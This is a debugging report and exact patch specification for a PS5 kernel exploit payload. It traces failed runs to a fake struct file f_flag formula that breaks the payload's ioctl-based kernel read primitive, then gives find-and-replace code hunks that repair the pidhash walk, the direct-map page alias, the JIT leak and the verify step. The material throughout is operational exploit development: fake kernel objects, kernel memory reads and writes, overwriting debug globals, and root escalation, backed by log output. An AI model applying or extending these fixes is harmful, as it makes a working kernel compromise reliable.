# probe714 — `alias=0x0` / `verifyOk=0` root cause + exact fix spec

Target: `galberik-userland/document/en/ps5/src/poc/payload.probe714.js` (1620 lines, PS5 14.00).
Static analysis only. Evidence: `galberik-userland/logs/host.log` (100 033 lines, 1267 P714 beacons,
100 `P714W` walk steps, 5 runs that reached `alias_check`). Operator applies; no on-console testing done here.

---

## Verdict

**NOT a race, not a DMA timing problem, not alias arithmetic — a deterministic regression in the
per-slot fake `f_flag` tag.** Confidence: high (log-proven, 5/5 failures identical, 5/5 successes are
the pre-regression payload).

`p714PutU32(page24, offs[i] + 0x24, (P714_FAKE_FLAGS & ~0xff) | (i & 0xff))` replaces the whole low
byte of the fake `struct file`'s `f_flag` with the raw slot index. `kern_ioctl()` rejects any file with
`(f_flag & (FREAD|FWRITE)) == 0` → **EBADF**. Every slot whose index is a multiple of 4
(`0,4,8,12,16,20,24,28,32,36,40`) therefore has an ioctl-dead read primitive: the `ioctl` returns `-1`
and **never writes its dword into `q.drOut`**, which is zeroed once in `poc_prepare` and never again.
The stale dword then silently poisons whatever 64-bit value was being assembled.

Two dead slots sit directly on the alias path:

| slot | used by | consequence |
|---|---|---|
| **24** | `sr2` = `pidhashtbl` **low** dword (`R===19`) | `phash = 0x<dmap_hi>_00000000` → `bucket = dmapBase + (pid&mask)*8` → garbage → walk dies at step 1 → `pageOk=0`, `alias=0x0` |
| **36** | `dRd0` = low dword of **every** walked pointer (`phase==='walk'`) | low 32 bits of `lo` are stale in every walk round |
| 28 | `sr6` (`security_flags` low dword) **and** `vRd0` | `flagsPre[0]`/`flagsPost[0]` low half stale → `verifyOk=0` even with a good alias |
| 32 | `sr10` (`qa` low dword) and `vRd4` | same for `flagsPost[2]` |
| 4, 12 | `rdRef`, `rdCapsHi`/`rdCapsHiSet` | cred diagnostics garbage (root still works, `fchown`/`fchmod` have no flag check) |
| 8 | `jrC1Hi` | `jitLeakOk=0` → JIT path silently skipped (`jit=-2`) |
| 40 | `wr0`/`twr` target | **unaffected** — `fchown` does not check `FREAD|FWRITE` |

So the fix is one formula, and it repairs the alias, the verify compare, and the JIT leak at once.

---

## Evidence

### 1. Every failing run dies on the first walk read, with the same fingerprint

```
P714W step=bucket|val=0x00000000000000ff|phase=restore      (runs 48, 49, 73, 78, 87 — all five)
```

`val = 0x00000000000000ff` decomposes exactly as predicted:

* `drOut[0..3]` (slot 36 — **dead**) = stale bytes left by `R===19`'s `sr0`, i.e. `pidhash` low dword `0x000000ff`;
* `drOut[4..7]` (slot 37 — live) = a fresh read of the bogus bucket address, `0x00000000`.

`lo = 0x00000000_000000ff` → `canon(lo)` false → `q.phase = 'restore'` (payload line 1301) → the walk
never calls `p714RecordLeaf`, so `q.dmapAlias` stays `0n` and `q.pageOk` stays `false`.

### 2. The bucket address was already poisoned one round earlier

Failing run 78 (`17:0x`):

```
P714L pid=100|mask=0x00000000000000ff|hash=0xfffff2d800000000|d1=485|d2=352|
      dmap=0xfffff2d800000000|bucket=0xfffff2d800000320|...
POC_RESULT round=19|idx=3|tag=sr2|rax=54|ret=0xffffffffffffffff      <-- EBADF
POC_RESULT round=19|idx=7|tag=sr6|rax=54|ret=0xffffffffffffffff      <-- EBADF
POC_RESULT round=19|idx=11|tag=sr10|rax=54|ret=0xffffffffffffffff    <-- EBADF
```

`hash == dmap` is not a coincidence: `phash = mk64(pre[2], pre[3])` with `pre[2]` (slot 24, dead) left
at zero and `pre[3]` = the real `pidhashtbl` high dword `0xfffff2d8`. `bucket = phash + 100*8 = dmap+0x320`
— i.e. **direct-map offset 0x320, physical address 0x320**, which reads back `0xff`-ish garbage.

Healthy run 13: `hash=0xffff8e9701765000 | bucket=0xffff8e9701765280` → `step=bucket|val=0xffff8e9758ba0cf0` (a real `struct proc`).

### 3. `sr` failure pattern is exactly `index % 4 == 0`

```
run 5,13,16,23,47 : sr0..sr13 all ret=0            -> walk reaches alias_check, verifyOk path runs
run 48,49,73,78,87: sr2 FAIL, sr6 FAIL, sr10 FAIL  -> alias=0x0
```

`sr{2,6,10}` use fds `hitFd+24/28/32` → slots 24/28/32 → `f_flag = 0x12345618/0x1234561c/0x12345620`
→ `f_flag & 3 == 0` → `kern_ioctl` EBADF. All other `sr` slots have bit0 or bit1 set and succeed.

### 4. The "50–70 %" is a payload version boundary, not a coin flip

`P714F` proves which flag scheme each run used:

```
run 47 (16:46, SUCCESS): P714F ready=1|p24=22|tbB=0|tbOff=0x8|...|hit=1024|ok=1|vals=...,1024:305419899,...
                                                             ^ no slot=/ncand= fields, val 305419899 = 0x1234567b (uniform flags)
run 78 (17:0x, FAIL)   : P714F ready=1|p24=21|tbB=16|tbOff=0x2a8|slot=0|ncand=1|...|hit=14|ok=1|vals=14:305419776
                                                             ^ slot= present, val 305419776 = 0x12345600 (per-slot tag, slot 0)
```

Every success predates the per-slot tagging; every failure postdates it. With the current payload the
alias path **cannot** succeed — it is 0 %, not 50–70 %.

### 5. Alias arithmetic is correct — do not touch it

`alias = dmapBase + phys` verified against three live leaves, including the >4 GiB carry case:

```
run 13: phys=0x0000000003cd4064 dmap=0xffff8e9700000000 -> alias=0xffff8e9703cd4064  aliasOk=1
run 16: phys=0x00000004314fc064 dmap=0xffff8e9700000000 -> alias=0xffff8e9b314fc064  aliasOk=1
run 47: phys=0x000000000fdb4064 dmap=0xffffca8b00000000 -> alias=0xffffca8b0fdb4064  aliasOk=1
```

`dm = 0xffff800000000000 | (d1<<39) | (d2<<30)` with `(d1,d2)` from the two statics is likewise fine
(`aliasOk=1` means the alias re-read `flagsPre` byte-for-byte). The 1 GiB (`d2<<30`) term is part of the
base, and `BigInt` addition carries correctly past bit 32. No change needed.

---

## Trace (failure, current payload)

1. `R===16` writes `page24`; slot *i* gets `f_flag = 0x12345600 | i` (line 1144).
2. `R===19` fires 14 `ioctl(hitFd+22+i, 0x4004a101, drOut+i*4)`. Slots 24/28/32 → `EBADF`, their
   dwords in `drOut` keep their previous contents (zeros on the first pass).
3. `phash` loses its low dword → `bucket = dmapBase + (pid & mask) * 8`.
4. `R===20` walk step `bucket` reads that bogus address; its own low dword is stale too (slot 36 dead).
5. `canon(lo)` fails → `q.phase = 'restore'` → `p714RecordLeaf` never runs → `dmapAlias = 0n`,
   `pageOk = 0`, `aliasOk = 0`, `testOk = 0`, `copyOk = 0`, `verifyOk = 0`.
6. Root/cred (`fchown`/`fchmod`/`setuid`, no flag gate) is unaffected → `rootOk=1 rootFinal=1`.
   That is exactly the reported signature.

---

## Fix

Primary fix is hunk **A1–A3** (the flag formula). Hunks **B/C** are the requested bounded in-run retry
plus the beacon counters; they also stop a *silent* bad read from being written into the debug globals.

Every anchor below was grep-verified unique in the current file, applied to a sandbox copy
(`/tmp/p714_patched.js`) and `node --check`ed clean.

### A1 — new constants (after line 47 `const P714_FAKE_FLAGS = 0x1234567b;`)

Find:
```js
const P714_FAKE_FLAGS = 0x1234567b;
```
Replace:
```js
const P714_FAKE_FLAGS = 0x1234567b;
// Per-slot fake f_flag: slot index in bits 7:2, FREAD|FWRITE always set.
// kern_ioctl() returns EBADF when a file has neither bit, which silently
// killed every slot whose index was a multiple of 4 (4/8/12/.../36).
const P714_SLOT_FLAGS = (i) => ((((P714_FAKE_FLAGS & ~0xff) | ((i & 0x3f) << 2)) | 0x03) >>> 0);
const P714_STATIC_RETRY_MAX = 2;        // re-reads of the round-19 static batch
const P714_WALK_RETRY_MAX = 4;          // extra rounds a stale walk read may cost
const P714_WALK_RETRY_R = 40;           // last round a walk retry may be spent on
```

Tag properties (checked for `i = 0..43`): all tags have bits 0+1 set; all 44 `F_GETFL` values are
distinct (so `slotWant.indexOf()` identification is unchanged); max low byte `0xaf`; bit 18 (`O_EXEC`)
untouched, so `p714FgetflExpected()` still returns the flag word verbatim.

### A2 — expected `F_GETFL` table (line 1045)

Find:
```js
      q.slotWant.push(p714FgetflExpected((P714_FAKE_FLAGS & ~0xff) | (i & 0xff)) >>> 0);
```
Replace:
```js
      q.slotWant.push(p714FgetflExpected(P714_SLOT_FLAGS(i)) >>> 0);
```

### A3 — fake `f_flag` written into `page24` (line 1144)

Find:
```js
        p714PutU32(page24, offs[i] + 0x24, (P714_FAKE_FLAGS & ~0xff) | (i & 0xff));
```
Replace:
```js
        p714PutU32(page24, offs[i] + 0x24, P714_SLOT_FLAGS(i));
```

> A2 and A3 must land together: the hit-slot identification at `R===16` compares `F_GETFL` against
> `slotWant`. Applying only one of them makes `hit` unresolvable (`ok=0`) and wastes every run.

### B1 — new state (after line 342)

Find:
```js
  q.walkStep = 'idle'; q.dynAddr = 0n; q.pageOk = false; q.aliasOk = false;
```
Replace:
```js
  q.walkStep = 'idle'; q.dynAddr = 0n; q.pageOk = false; q.aliasOk = false;
  q.staticTries = 0; q.srRet = []; q.statOk = false; q.walkRetry = 0; q.walkStale = 0;
```

### B2 — round that re-reads the static batch (run side, line 669)

Find:
```js
    if (q.phase === 'walk') {
      try {
        const cur = read_buffer(q.srcBuf, P714_SZ);
        const np = new Uint8Array(P714_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p714PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
```
Replace:
```js
    if (q.phase === 'static_rd') {
      for (let i = 0; i < 14; i++) calls.push(p714S(54, [q.hitFd + 22 + i, 0x4004a101, q.drOut + i * 4], 'sr' + i));
    } else if (q.phase === 'walk') {
      try {
        const cur = read_buffer(q.srcBuf, P714_SZ);
        const np = new Uint8Array(P714_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p714PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
```
Identical call list and tags to `R===19`, so the existing handler can consume it unchanged.

### B3 — route the retry round back into the statics handler (done side, line 1257)

Find (the **poc_done** copy — the 3-line anchor disambiguates it from the identical `if (R === 19) {`
in `poc_run`):
```js
  if (R === 19) {
    const err = p714ReadErrno(v, q);
    const okCond = (q.exploitReady && q.readSafe && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.twentyTwo);
```
Replace:
```js
  if (R === 19 || (R > 19 && q.lastPhase === 'static_rd')) {
    const err = p714ReadErrno(v, q);
    const okCond = (q.exploitReady && q.readSafe && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.twentyTwo);
```

### B4 — validate the statics, retry on poison (done side, line 1284)

Find:
```js
    q.bucketAddr = bucket; q.phase = (q.pid > 0 && q.hitFd >= 0 ? 'walk' : 'restore');
    q.walkStep = 'bucket'; q.dynAddr = bucket; q.walkLabel = 'S'; q.walkVA = q.dbgS;
    const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
```
Replace:
```js
    const srRet = []; for (let i = 0; i < 14; i++) srRet.push(rv('sr' + i));
    q.srRet = srRet;
    const srOk = srRet.every((x) => x === 0);
    // A dead ioctl never writes its drOut dword, so one bad read silently
    // keeps the previous value and poisons pidhashtbl/dmap/flagsPre.
    // All-ones means the ioctl handed back a sentinel instead of memory; the
    // derived flagsNew would then write 0xffff.. over the debug globals.
    const flagsSane = [preSf, preT, preQa, preUt].every((x) => x !== 0xffffffffffffffffn);
    const statOk = (srOk && flagsSane && mask > 0n && mask < 0x10000n && phash >= 0xffff800000000000n && (phash & 7n) === 0n && d1 > 0 && d1 < 512 && d2 < 512);
    q.statOk = statOk;
    q.bucketAddr = bucket;
    if (!statOk && q.staticTries < P714_STATIC_RETRY_MAX) { q.staticTries++; q.phase = 'static_rd'; }
    else q.phase = (statOk && q.pid > 0 && q.hitFd >= 0 ? 'walk' : 'restore');
    q.walkStep = 'bucket'; q.dynAddr = bucket; q.walkLabel = 'S'; q.walkVA = q.dbgS;
    const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
```

### C1 — walk-read liveness gate + bounded same-step retry (done side, line 1298)

Find:
```js
      const canon = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      let step = q.walkStep;
      if (step === 'bucket') {
```
Replace:
```js
      const canon = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      let step = q.walkStep;
      const rdRet = [rv('dRd0'), rv('dRd1'), rv('dRd2'), rv('dRd3')];
      if (!rdRet.every((x) => x === 0)) {
        // drOut still holds the previous round's bytes; advancing on them
        // would walk a stale pointer. Re-issue the same read next round.
        q.walkStale++;
        if (q.walkRetry < P714_WALK_RETRY_MAX && R <= P714_WALK_RETRY_R) q.walkRetry++;
        else q.phase = 'restore';
        p714Sync('P714W', `step=${step}|stale=1|rd=${rdRet.join(',')}|rty=${q.walkRetry}|staleN=${q.walkStale}|phase=${q.phase}`);
        return false;
      }
      if (step === 'bucket') {
```
`q.walkStep` / `q.dynAddr` are left untouched, so the next round re-issues the *same* read — the only
address we already know is safe to dereference. The groom, the alignment band probe, the `trunc0/trunc2`
order and the root path are untouched.

### C2 — retry counters on `P714L` (line 1286)

Find (substring of the existing template literal):
```js
|newUt=${h64(newUt)}|phase=${q.phase}|err=${err}`);
```
Replace:
```js
|newUt=${h64(newUt)}|sr=${srRet.map((x) => (x === 0 ? 1 : 0)).join('')}|statOk=${statOk ? 1 : 0}|sTry=${q.staticTries}|phase=${q.phase}|err=${err}`);
```
`sr=11111111111111` = all 14 static reads live; a `0` marks the dead slot directly.

### C3 — retry counters on the final `P714$` (line 1612)

Find (substring):
```js
|jit=${q.jitRet}|jitBits=${q.jitBitsOk ? 1 : 0}|jitOk=${q.jitOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
```
Replace:
```js
|jit=${q.jitRet}|jitBits=${q.jitBitsOk ? 1 : 0}|jitOk=${q.jitOk ? 1 : 0}|statOk=${q.statOk ? 1 : 0}|sTry=${q.staticTries}|wRty=${q.walkRetry}|wStale=${q.walkStale}|phase=${q.phase}|err=${err}`);
```

---

## Round budget (retries cannot starve cleanup)

Measured from successful run 13 (`host.log`, pre-JIT build):

```
R19 statics | R20-28 S walk (9) | R29-31 alias | R32-34 ptePage | R35-38 testVA
R39 copypte | R40 testwrite | R41 remap_read | R42 remap_write | R43 verify | R44-71 cleanup
```

Cleanup needs `ceil(8220 / 690) = 12` rounds and had 28. With the JIT + donor phases (`jit_cred`,
`jit_read`, `jit_write`, donor walk, `donor_zero`, `donor_write`, `donor_post` ≈ +9) verify lands
around R52 and cleanup still gets ~19 rounds. The retry budget is capped at `2 + 4 = 6` rounds and
`P714_WALK_RETRY_R = 40` refuses retries once the tail would eat the reserve, so the 12 cleanup rounds
are always available. Do **not** raise `P714_CLOSE_PER_ROUND`: 690 closes × 5 qwords ≈ 3450 of the 3584
qwords between `ROP_H` and `ROP_LIMIT` (`native/rop.js`), it is already at the chain ceiling.

---

## Verification performed here

* Anchors: each Find block above matched exactly once in the current file.
* `cp` → apply all 9 hunks → `node --check /tmp/p714_patched.js` → clean.
* Tag table generated for `i = 0..43`: 0 collisions, 0 slots with `f_flag & 3 == 0`
  (old formula: slots `0,4,8,12,16,20,24,28,32,36,40` dead).
* `diff -u` against the original is exactly the 9 hunks; no groom, band-probe or root-path lines touched.

## What to expect on the next run

* `P714L … sr=11111111111111|statOk=1|sTry=0`
* `P714W step=bucket|val=0xffff….…` (a canonical `struct proc`, never `0xff`)
* `P714P … aliasOk=1`, then `P714K … readMatch=1|verifyOk=1`
* `P714$ … pageOk=1|aliasOk=1|verifyOk=1|rootFinal=1|statOk=1|sTry=0|wRty=0|wStale=0`
* `jit=`/`jitOk=` should come back to life as a side effect (slot 8 was dead).

If `wRty`/`wStale` are non-zero, a *real* transient read failure happened and the retry absorbed it —
that is the signal to look at, not the alias.

## Caveats

* **One of the three cited "successes" is a false positive.** Run 16 (`alias=0xffff8e9b314fc064`) shows
  `preSf=preT=preQa=preUt=0xffffffffffffffff` in `P714L` and `postSf=0xffffffffffffffff` in `P714K`:
  the compare was tautological and the run wrote `0xffff…` over the debug globals. Hunk B4's
  `flagsSane` check turns that case into a retry/abort instead of a bogus `verifyOk=1`.
* `q.wantFake` (`0x1234567b`) now coincides with `slotWant[30]`; it is only used by the unreachable
  `probe_fds` phase (nothing assigns `q.phase = 'probe_fds'`) and in log text. Left alone deliberately.
* Slots ≥ 16 now carry `FASYNC`/`FFSYNC` in the tag bits. Neither is consulted on the paths this payload
  uses (`kern_ioctl` only special-cases `FIONBIO`/`FIOASYNC`/`FIOCLEX`; `fchown`/`fchmod`/`F_GETFL` do
  not read them), and cleanup only decrements the fake `f_count = 0x10`, never reaching `fo_close`.
* `drOut` is still never re-zeroed; after this fix no read on the alias path is expected to fail, and
  hunk C1 turns any future failure into a retry instead of a silent stale value.
